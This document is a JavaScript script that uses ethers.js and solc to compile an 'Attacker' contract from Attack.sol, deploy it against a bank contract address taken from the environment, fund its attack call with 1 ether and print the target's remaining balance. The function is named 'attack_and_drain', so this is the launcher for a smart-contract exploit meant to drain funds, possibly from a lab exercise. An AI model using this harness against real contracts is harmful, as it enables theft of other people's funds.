import "dotenv/config"
import { ethers } from "ethers";
import solc from "solc";
import fs from "fs";

const provider=new ethers.JsonRpcProvider(process.env.URL);
const contractAddress=process.env.BANK_ADDR;
const wallet=new ethers.Wallet(process.env.PRIVATE_KEY,provider);

async function attack_and_drain(){
    const file=fs.readFileSync("Attack.sol","utf-8");
    const input={
        language: "Solidity",
        sources:{
            "Attack.sol": {content: file},
        },
        settings:{
            outputSelection:{
                "*": {"*": ["abi","evm.bytecode"]},
            },
        },
    };

    const output=JSON.parse(solc.compile(JSON.stringify(input)));
    const contractFile=output.contracts["Attack.sol"]["Attacker"];
    const abi=contractFile.abi;
    const bytecode='0x' + contractFile.evm.bytecode.object;

    const factory=new ethers.ContractFactory(abi,bytecode,wallet);

    const contract=await factory.deploy(contractAddress);
    await contract.waitForDeployment();

    console.log("Contract deployed at: ",await contract.getAddress());

    const tx=await contract.attacker({
        value: ethers.parseEther("1"),
    });
    await tx.wait();
    const balance=await provider.getBalance(contractAddress);
    console.log(balance);
}

attack_and_drain();